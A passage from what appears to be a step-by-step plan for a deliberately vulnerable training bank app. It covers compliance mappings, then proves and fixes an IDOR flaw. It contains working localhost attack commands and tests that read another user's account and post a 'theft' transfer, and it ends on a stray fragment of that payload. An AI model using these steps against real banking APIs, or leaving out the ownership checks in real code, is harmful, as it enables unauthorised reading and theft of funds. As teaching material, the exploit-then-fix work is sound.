| V14.5.3 | CORS allows only trusted origins | fail | `backend/.../SecurityConfig.java` | `allowedOriginPatterns("*")`; topic 06 |
```

- [ ] **Step 4: Write `docs/compliance/iso27001-mapping.md`**

```markdown
# ISO/IEC 27001:2022 Annex A — control mapping

**Important:** ISO 27001 certifies an *organisation's* information security
management system, not a codebase. A repository can supply *evidence* that
supports specific Annex A controls; it can never itself be "ISO certified".
This document maps the technical controls implemented here to the Annex A
controls they contribute evidence toward.

| Control | Title | Status | Implemented by | Evidence |
|---|---|---|---|---|
| A.5.15 | Access control | partial | topic 02 | ASVS V4.1.1, V4.2.1 |
| A.5.18 | Access rights | not started | topic 03 | — |
| A.8.2 | Privileged access rights | not started | topic 03 | — |
| A.8.3 | Information access restriction | partial | topic 02 | ASVS V4.1.2 |
| A.8.5 | Secure authentication | partial | topic 01, topic 03 | Keycloak OIDC, `keycloak/realm.json` |
| A.8.8 | Management of technical vulnerabilities | not started | topic 07 | — |
| A.8.9 | Configuration management | not started | topic 06 | — |
| A.8.15 | Logging | not started | topic 08 | — |
| A.8.24 | Use of cryptography | partial | topic 01, topic 03 | JWT signature validation, `application.yml` |
| A.8.26 | Application security requirements | partial | this repository | ASVS L1 checklist |
| A.8.28 | Secure coding | partial | topics 02, 04, 05 | — |
| A.8.29 | Security testing in development and acceptance | partial | topic 02 onward | `security-tests/` |

**Status values:** `not started`, `partial` (some evidence, gaps remain),
`evidenced` (every supporting ASVS row passes).
```

- [ ] **Step 5: Update the topic 01 row in `README.md`**

Change the topic 01 row of the topics table to:

```markdown
| 01 | `01-base-app` | *(scaffolding — no lesson)* | — | ✅ done |
```

- [ ] **Step 6: Remove the placeholder files**

```powershell
git rm docs/topics/.gitkeep docs/exploits/.gitkeep docs/compliance/.gitkeep
```

- [ ] **Step 7: Verify the stack still comes up clean**

```powershell
docker compose down -v
docker compose up -d --build
Start-Sleep -Seconds 60
.\scripts\smoke.ps1
```

Expected: `Stack is healthy.`

- [ ] **Step 8: Commit and merge topic 01 to main**

```powershell
git add docs README.md
git commit -m "docs: document topic 01 and add compliance matrices"
git checkout main
git merge --no-ff 01-base-app -m "merge: topic 01 base application"
git push -u origin main
git push origin 01-base-app
```

Expected: `main` now contains the full application.

---

## Task 11: Prove the broken access control is exploitable (tag `02-vuln`)

**Files:**
- Create: `security-tests/pom.xml`, `security-tests/src/test/java/local/bank/security/TokenClient.java`, `security-tests/src/test/java/local/bank/security/BrokenAccessControlTest.java`, `docs/exploits/02-broken-access-control.md`

**Interfaces:**
- Consumes: the running stack from topic 01; `BANK_BASE_URL` and `KEYCLOAK_BASE_URL` environment variables set by `scripts/mvn.ps1`.
- Produces: `TokenClient.tokenFor(String username) : String` — a password-grant access token for a lab user. `BrokenAccessControlTest` — the attack suite. Task 12 flips its assertions.

The flaw already exists: topic 01 shipped `AccountService.findById` and
`TransferService.transfer` without ownership checks. So this branch's `02-vuln`
commit does not plant a flaw — it *proves* the existing one is exploitable, with a
reproducible PoC and an automated test. That is the honest version of the
vuln-then-fix cycle when the flaw is inherited.

- [ ] **Step 1: Create the topic branch and confirm the stack is up**

```powershell
git checkout main
git checkout -b 02-broken-access-control
docker compose up -d --build
Start-Sleep -Seconds 60
.\scripts\smoke.ps1
```

Expected: `Stack is healthy.`

- [ ] **Step 2: Perform the attack by hand first**

Do this before writing any test. Typing the attack yourself is what makes IDOR
click — you are changing one number in a URL and reading someone else's money.

```powershell
$body = @{ client_id='bank-frontend'; grant_type='password'; username='alice'; password='password' }
$aliceToken = (Invoke-RestMethod -Method Post -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token -Body $body).access_token
$h = @{ Authorization = "Bearer $aliceToken" }

# Legitimate: alice reads her own account.
Invoke-RestMethod http://localhost:8081/api/accounts/1001 -Headers $h

# The attack: same token, bob's account id.
Invoke-RestMethod http://localhost:8081/api/accounts/2002 -Headers $h
```

Expected: the second call returns `200` with `ownerUsername : bob` and bob's balance. Alice, authenticated as herself, just read another customer's account.

- [ ] **Step 3: Escalate the attack from reading to stealing**

```powershell
$h2 = @{ Authorization = "Bearer $aliceToken"; 'Content-Type' = 'application/json' }
# The attack: alice debits bob's account (2002) and credits her own (1001).
$theft = '{"fromAccountId":2002,"toAccountId":1001,"amount":500.00,"description":"theft"}'
Invoke-RestMethod -Method Post http://localhost:8081/api/transfers -Headers $h2 -Body $theft

# Confirm bob was robbed.
Invoke-RestMethod http://localhost:8081/api/accounts/2002 -Headers $h
```

Expected: the POST returns `204`, then bob's balance has dropped by 500 — alice moved money out of an account she does not own. Reset the data before writing the automated test so its assertions are deterministic:

```powershell
docker compose restart backend
Start-Sleep -Seconds 15
```

(`ddl-auto: create-drop` plus `data.sql` re-seeds the database every time the backend restarts.)

- [ ] **Step 4: Write `security-tests/pom.xml`**

A standalone Maven module — it is a black-box HTTP client, not part of the backend build. It reads the two base URLs from environment variables so it works both from the host and from inside the `scripts/mvn.ps1` container (which sets them to `host.docker.internal`).

```xml
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 https://maven.apache.org/xsd/maven-4.0.0.xsd">
  <modelVersion>4.0.0</modelVersion>

  <groupId>local.bank</groupId>
  <artifactId>security-tests</artifactId>
  <version>0.1.0</version>

  <properties>
    <maven.compiler.release>21</maven.compiler.release>
    <project.build.sourceEncoding>UTF-8</project.build.sourceEncoding>
  </properties>

  <dependencies>
    <dependency>
      <groupId>org.junit.jupiter</groupId>
      <artifactId>junit-jupiter</artifactId>
      <version>5.11.3</version>
      <scope>test</scope>
    </dependency>
    <dependency>
      <groupId>io.rest-assured</groupId>
      <artifactId>rest-assured</artifactId>
      <version>5.5.0</version>
      <scope>test</scope>
    </dependency>
  </dependencies>

  <build>
    <plugins>
      <plugin>
        <groupId>org.apache.maven.plugins</groupId>
        <artifactId>maven-surefire-plugin</artifactId>
        <version>3.5.2</version>
      </plugin>
    </plugins>
  </build>
</project>
```

- [ ] **Step 5: Write `security-tests/src/test/java/local/bank/security/TokenClient.java`**

```java
package local.bank.security;

import io.restassured.RestAssured;

/** Fetches a password-grant access token for a lab user from Keycloak. */
public final class TokenClient {

    static final String KEYCLOAK_BASE_URL =
            System.getenv().getOrDefault("KEYCLOAK_BASE_URL", "http://localhost:8080");
    static final String BANK_BASE_URL =
            System.getenv().getOrDefault("BANK_BASE_URL", "http://localhost:8081");

    private TokenClient() {
    }

    public static String tokenFor(String username) {
        return RestAssured.given()
                .baseUri(KEYCLOAK_BASE_URL)
                .contentType("application/x-www-form-urlencoded")
                .formParam("client_id", "bank-frontend")
                .formParam("grant_type", "password")
                .formParam("username", username)
                .formParam("password", "password")
                .when()
                .post("/realms/bank/protocol/openid-connect/token")
                .then()
                .statusCode(200)
                .extract()
                .path("access_token");
    }
}
```

- [ ] **Step 6: Write the attack suite asserting the flaw is exploitable**

At `02-vuln` these tests assert the attack **succeeds**. Task 12 flips every expectation.

`security-tests/src/test/java/local/bank/security/BrokenAccessControlTest.java`:

```java
package local.bank.security;

import io.restassured.RestAssured;
import org.junit.jupiter.api.Test;

import static local.bank.security.TokenClient.BANK_BASE_URL;
import static org.hamcrest.Matchers.equalTo;

/**
 * Topic 02 — A01 Broken Access Control (IDOR).
 * At tag 02-vuln these tests assert the attack SUCCEEDS, proving the flaw is real.
 * Task 12 flips them to assert the attack is blocked (403).
 */
class BrokenAccessControlTest {

    @Test
    void aliceCanReadBobsAccount() {
        String aliceToken = TokenClient.tokenFor("alice");

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + aliceToken)
                .when()
                .get("/api/accounts/2002")
                .then()
                .statusCode(200)                        // FLAW: should be 403
                .body("ownerUsername", equalTo("bob")); // alice reads bob's data
    }

    @Test
    void aliceCanDebitBobsAccount() {
        String aliceToken = TokenClient.tokenFor("alice");
        String theft = "{\"fromAccountId\":2002,\"toAccountId\":1001,"
                + "\"amount\":500.00,\"description\":\"theft\"}";

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + aliceToken)
                .header("Content-Type", "application/json")
                .body(theft)
                .when()
                .post("/api/transfers")
                .then()
                .statusCode(204);                       // FLAW: should be 403
    }

    @Test
    void aliceCanStillReadHerOwnAccount() {
        String aliceToken = TokenClient.tokenFor("alice");

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + aliceToken)
                .when()
                .get("/api/accounts/1001")
                .then()
                .statusCode(200)
                .body("ownerUsername", equalTo("alice"));
    }
}
```

- [ ] **Step 7: Run the attack suite against the running stack — it must PASS**

```powershell
docker compose restart backend
Start-Sleep -Seconds 15
.\scripts\mvn.ps1 security-tests test
```

Expected: `Tests run: 3, Failures: 0, Errors: 0`. All three passing means the attack works: alice read and debited bob's account. If `aliceCanDebitBobsAccount` fails because bob's balance was already changed by the manual Step 3, run `docker compose restart backend`, wait, and re-run.

- [ ] **Step 8: Write the exploit write-up `docs/exploits/02-broken-access-control.md`**

```markdown
# Exploit — IDOR on `/api/accounts/{id}` and `/api/transfers`

**Topic:** 02 — Broken Access Control (OWASP A01:2021)
**Tags:** exploitable at `02-vuln`, blocked at `02-fixed`

## Setup

```powershell
docker compose up -d --build
.\scripts\smoke.ps1
```

## The vulnerability

The backend checks *authentication* (is the JWT valid?) but not *authorization*
(does this user own this account?). `AccountService.findById` and
`TransferService.transfer` both accept the caller's username and ignore it.

## Reproduce — read another customer's account

```powershell
$body = @{ client_id='bank-frontend'; grant_type='password'; username='alice'; password='password' }
$aliceToken = (Invoke-RestMethod -Method Post -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token -Body $body).access_token
$h = @{ Authorization = "Bearer $aliceToken" }

Invoke-RestMethod http://localhost:8081/api/accounts/2002 -Headers $h
```

Expected at `02-vuln`: `200 OK`, `ownerUsername : bob`, bob's balance.
Expected at `02-fixed`: `403 Forbidden`.

## Reproduce — steal another customer's money

```powershell
$h2 = @{ Authorization = "Bearer $aliceToken"; 'Content-Type' = 'application/json' }
$theft = '{"fromAccountId":2002,"toAccountId":1001,"amount":500.00,"description":"theft"}'
Invoke-RestMethod -Method Post http://localhost:8081/api/transfers -Headers $h2 -Body $theft
```

Expected at `02-vuln`: `204`, and bob's balance drops by 500.
Expected at `02-fixed`: `403 Forbidden`, bob's balance unchanged.

## Why it matters in banking

A single missing ownership check exposes — and drains — every customer account by
iterating account ids. This is the most common serious flaw in real banking APIs.

## Automated proof

`security-tests/.../BrokenAccessControlTest` encodes both attacks. At `02-vuln`
it asserts they succeed; at `02-fixed` it asserts `403`. The `git diff` between the
tags is the lesson.
```

- [ ] **Step 9: Commit and tag the vulnerable state**

```powershell
git add security-tests docs/exploits/02-broken-access-control.md
git commit -m "test: prove IDOR on accounts and transfers is exploitable"
git tag 02-vuln
```

---

## Task 12: Enforce ownership and flip every assertion (tag `02-fixed`)

**Files:**
- Modify: `backend/src/main/java/local/bank/service/AccountService.java`, `service/TransferService.java`
- Modify: `backend/src/test/java/local/bank/service/AccountServiceTest.java`, `service/TransferServiceTest.java`
- Modify: `security-tests/src/test/java/local/bank/security/BrokenAccessControlTest.java`

**Interfaces:**
- `AccountService.findById` and `TransferService.transfer` keep the same signatures but now throw `403 Forbidden` when the caller is not the account owner. The `callerUsername` parameter, ignored in topic 01, becomes load-bearing.

- [ ] **Step 1: Enforce ownership in `AccountService.findById`**

Replace the `findById` method:

```java
    /**
     * TOPIC 02 FIX (A01): the caller may only read an account they own.
     */
    public Account findById(Long accountId, String callerUsername) {
        Account account = accountRepository.findById(accountId)
                .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND, "Account not found"));
        if (!account.getOwner().getUsername().equals(callerUsername)) {
            throw new ResponseStatusException(HttpStatus.FORBIDDEN, "Not your account");
        }
        return account;
    }
```

- [ ] **Step 2: Enforce ownership in `TransferService.transfer`**

In `TransferService.transfer`, immediately after loading `from`, add the check:

```java
        if (!from.getOwner().getUsername().equals(callerUsername)) {
            throw new ResponseStatusException(HttpStatus.FORBIDDEN, "You do not own the source account");
        }
```

Place it before the balance is touched, so a rejected transfer moves no money. The `TransferService` already imports `ResponseStatusException` and `HttpStatus`.

- [ ] **Step 3: Replace the topic-01 flaw unit tests**

In `AccountServiceTest.java`, replace `findByIdReturnsAnyAccountRegardlessOfOwner` with:

```java
    @Test
    void findByIdReturnsTheCallersOwnAccount() {
        Account own = accountService.findById(1001L, "alice");
        assertThat(own.getOwner().getUsername()).isEqualTo("alice");
    }

    @Test
    void findByIdRejectsAccessToSomeoneElsesAccount() {
        assertThatThrownBy(() -> accountService.findById(2002L, "alice"))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(e -> ((ResponseStatusException) e).getStatusCode().value())
                .isEqualTo(403);
    }
```

Add the imports at the top of the file:

```java
import org.springframework.web.server.ResponseStatusException;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
```

In `TransferServiceTest.java`, replace `allowsTransferFromAnAccountTheCallerDoesNotOwn` with:

```java
    @Test
    void rejectsTransferFromAnAccountTheCallerDoesNotOwn() {
        assertThatThrownBy(() ->
                transferService.transfer(2002L, 1001L, new BigDecimal("100.00"), "theft", "alice"))
                .isInstanceOf(ResponseStatusException.class);

        Account bob = accountRepository.findById(2002L).orElseThrow();
        assertThat(bob.getBalance()).isEqualByComparingTo("3000.00"); // unchanged
    }
```

Add the imports at the top of `TransferServiceTest.java`:

```java
import org.springframework.web.server.ResponseStatusException;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
```

- [ ] **Step 4: Run the backend unit tests**

```powershell
.\scripts\mvn.ps1 backend test
```

Expected: `BUILD SUCCESS`, all tests green — the flaw tests now assert the secure behaviour.

- [ ] **Step 5: Flip the black-box attack suite to expect 403**

In `BrokenAccessControlTest.java`, rename the two attack tests and change their expected status:

```java
    @Test
    void aliceCannotReadBobsAccount() {
        String aliceToken = TokenClient.tokenFor("alice");

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + aliceToken)
                .when()
                .get("/api/accounts/2002")
                .then()
                .statusCode(403);   // attack blocked
    }

    @Test
    void aliceCannotDebitBobsAccount() {
        String aliceToken = TokenClient.tokenFor("alice");
        String theft = "{\"fromAccountId\":2002,\"toAccountId\":1001,"
                + "\"amount\":500.00,\"description\":\"theft\"}";

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + aliceToken)
                .header("Content-Type", "application/json")
                .body(theft)
                .when()
                .post("/api/transfers")
                .then()
                .statusCode(403);   // attack blocked
    }
```

Leave `aliceCanStillReadHerOwnAccount` unchanged — legitimate access must still work.

- [ ] **Step 6: Rebuild the backend and run the attack suite — it must still PASS (now proving 403)**

```powershell
docker compose up -d --build backend
Start-Sleep -Seconds 20
.\scripts\mvn.ps1 security-tests test
```

Expected: `Tests run: 3, Failures: 0, Errors: 0` — both attacks now get 403, legitimate access still returns 200.

- [ ] **Step 7: Commit and tag the fixed state**

```powershell
git add backend/src security-tests/src
git commit -m "fix: enforce account ownership, closing the IDOR (A01)"
git tag 02-fixed
```

---

## Task 13: Topic 02 documentation, compliance update, and merge

**Files:**
- Create: `docs/topics/02-broken-access-control.md`
- Modify: `docs/compliance/owasp-top10.md`, `docs/compliance/asvs-checklist.md`, `docs/compliance/iso27001-mapping.md`, `README.md`

**Interfaces:**
- Consumes: the completed topic 02 fix and tags.
- Produces: the three compliance matrices with A01 / V4 rows moved to `pass`, and topic 02 merged to `main`.

- [ ] **Step 1: Write `docs/topics/02-broken-access-control.md`**

```markdown
# Topic 02 — Broken Access Control (IDOR)

**Branch:** `02-broken-access-control`
**Vulnerability class:** A01:2021 Broken Access Control
**Tags:** `02-vuln` (exploitable) → `02-fixed` (patched)

## The flaw

`GET /api/accounts/{id}` and `POST /api/transfers` verified that the caller held
a valid token, but never that the caller owned the account. Alice, logged in
normally, read Bob's balance by changing `1001` to `2002` in the URL — and moved
money out of his account the same way. This is an Insecure Direct Object
Reference (IDOR).

## Why it matters in banking

Account enumeration exposes and drains every customer account from a single
missing check. It is the most common serious flaw in real banking APIs.

## The fix

Ownership is enforced in the service layer: the account's owner must equal the
caller's `preferred_username` from the JWT, otherwise `403 Forbidden`. See the
`git diff 02-vuln 02-fixed`. The black-box suite `BrokenAccessControlTest` proves
both that the attack is blocked and that legitimate access still works; two
backend unit tests pin the ownership rule at the service layer.

## Reproduce

See [`docs/exploits/02-broken-access-control.md`](../exploits/02-broken-access-control.md).

## Compliance impact

| Framework | Rows moved |
|---|---|
| OWASP Top 10 | A01 → covered |
| ASVS L1 | V4.1.1, V4.1.2, V4.1.3, V4.2.1 → pass |
| ISO 27001 | A.5.15, A.8.3 → evidenced |
```

- [ ] **Step 2: Update `docs/compliance/owasp-top10.md`**

Change the A01 row to:

```markdown
| A01 | Broken Access Control | `02-broken-access-control` | [PoC](../exploits/02-broken-access-control.md) | tag `02-fixed` |
```

- [ ] **Step 3: Update the V4 rows in `docs/compliance/asvs-checklist.md`**

Replace the four V4 rows with:

```markdown
| V4.1.1 | The application enforces access control on a trusted service layer | pass | `AccountService.findById`, `TransferService.transfer` (ownership check) | Topic 02 |
| V4.1.2 | User and data attributes used for access control cannot be manipulated by the client | pass | `BrokenAccessControlTest.aliceCannotReadBobsAccount` (403) | Topic 02 |
| V4.1.3 | The principle of least privilege is enforced per function | pass | tag `02-fixed` | Topic 02 |
| V4.2.1 | Direct object references are verified against the caller's authorisation | pass | `BrokenAccessControlTest` (both attacks return 403) | Topic 02 |
```

- [ ] **Step 4: Update the ISO rows in `docs/compliance/iso27001-mapping.md`**

Change the A.5.15 and A.8.3 rows to:

```markdown
| A.5.15 | Access control | evidenced | topic 02 | ASVS V4.1.1, V4.2.1 |
| A.8.3 | Information access restriction | evidenced | topic 02 | ASVS V4.1.2 |
```

- [ ] **Step 5: Update the topic 02 row in `README.md`**

```markdown
| 02 | `02-broken-access-control` | IDOR on accounts and transfers | A01 | ✅ done |
```

- [ ] **Step 6: Final verification on the branch**

```powershell
docker compose down -v
docker compose up -d --build
Start-Sleep -Seconds 60
.\scripts\smoke.ps1
.\scripts\mvn.ps1 security-tests test
```

Expected: `Stack is healthy.` and `Tests run: 3, Failures: 0, Errors: 0` (attacks blocked, legitimate access works).

- [ ] **Step 7: Commit and merge topic 02 to main**

```powershell
git add docs README.md
git commit -m "docs: document topic 02 and update compliance matrices"
git checkout main
git merge --no-ff 02-broken-access-control -m "merge: topic 02 broken access control"
git push origin main --tags
git push origin 02-broken-access-control
```

Expected: `main` contains the fix; tags `02-vuln` and `02-fixed` are on the remote.

---

## Self-Review

**Spec coverage:**
- Four-service architecture + compose → Tasks 2,3,4,9 ✓
- Repo layout / mvn wrapper → Task 1 ✓
- Seed identities alice/bob/admin → Task 3 (Keycloak) + Task 2 (DB) ✓
- Base app: `/api/me`, accounts, transfers → Tasks 4,5,6 ✓
- Base app: login + account list + transfer screens → Tasks 7,8 ✓
- Deliberately insecure base (IDOR, transfer, CORS, secrets) → Tasks 4,5,6 with flaw-pinning tests; documented in Task 10 ✓
- Keycloak→backend→frontend incremental verification → Tasks 3,4,9 ✓
- Smoke test → Task 9 ✓
- Topic 02 IDOR: prove exploitable (02-vuln) → fix (02-fixed) → Tasks 11,12 ✓
- Black-box attack test flips assertion → Task 11 (asserts success) → Task 12 (asserts 403) ✓
- Compliance: Top 10 + ASVS L1 + ISO → Tasks 10 (skeleton), 13 (A01/V4 moved to pass) ✓
- Cumulative branch chain + tags + README index → Tasks 1,10,11,12,13 ✓
- Per-branch docs (topics/exploits) → Tasks 10,11,13 ✓

**Placeholder scan:** the `*pending*` cells in Task 10's Top 10 map are intentional honest-gap markers, resolved for A01 in Task 13. The `TOPIC 0N` code comments are design markers, not work placeholders.

**Type consistency:** `findById(Long, String)` and `transfer(Long, Long, BigDecimal, String, String)` signatures are stable from Tasks 5/6 through Task 12 (behaviour changes, signatures do not). `TokenClient.tokenFor`, `BANK_BASE_URL`, `preferred_username` consistent across Tasks 11–12. `findByOwnerUsername`, `findByFromAccountIdOrToAccountIdOrderByCreatedAtDesc` consistent between Task 5 and consumers.
$theft = '{"fromAccountId":2002,"toAccountId":1001,"amount":500.00,"description